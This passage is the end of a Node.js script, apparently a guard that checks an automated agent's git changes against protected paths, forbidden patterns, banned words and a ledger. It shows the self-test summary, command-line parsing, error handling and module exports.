  if (failures.length) { console.error(`autopilot-guard self-test: ${failures.length} problems in ${cases} cases`); for (const failure of failures) console.error(`  - ${failure}`); return 1; }
  console.log(`autopilot-guard self-test: ${cases} cases passed (${PROTECTED.length} protected patterns, ${ALLOWED.length} allowed areas, ${FORBIDDEN.length + FORBIDDEN_MARKUP.length} forbidden patterns, ${BANNED.length} banned words and labels, the ledger, and real commits)`);
  return 0;
}

function main(argv) {
  if (argv.includes('--self-test')) return selfTest();
  const options = {};
  for (let i = 0; i < argv.length; i += 1) {
    if (argv[i] === '--json') options.json = true;
    else if (['--base', '--head', '--branch', '--pr'].includes(argv[i]) && argv[i + 1] !== undefined) { options[argv[i].slice(2)] = argv[i + 1]; i += 1; }
    else { console.error(`autopilot-guard: unknown argument ${argv[i]}\nUsage: node scripts/autopilot-guard.cjs --base <git-ref> --head <git-ref> [--branch <name>] [--json] | --self-test`); return 2; }
  }
  try {
    const result = check(options);
    console.log(options.json ? JSON.stringify(result) : report(result));
    return result.ok ? 0 : 1;
  } catch (error) {
    if (!(error instanceof GitError)) throw error;
    console.error(`autopilot-guard: ${error.message}\nUsage: node scripts/autopilot-guard.cjs --base <git-ref> --head <git-ref> [--branch <name>] [--json] | --self-test`);
    return 2;
  }
}

if (require.main === module) process.exitCode = main(process.argv.slice(2));

module.exports = { PROTECTED, ALLOWED, FORBIDDEN, BANNED, LIMITS, LEDGER, LEDGER_LINES, RECORDS, check, judge, ledgerProblems, protectedBy };
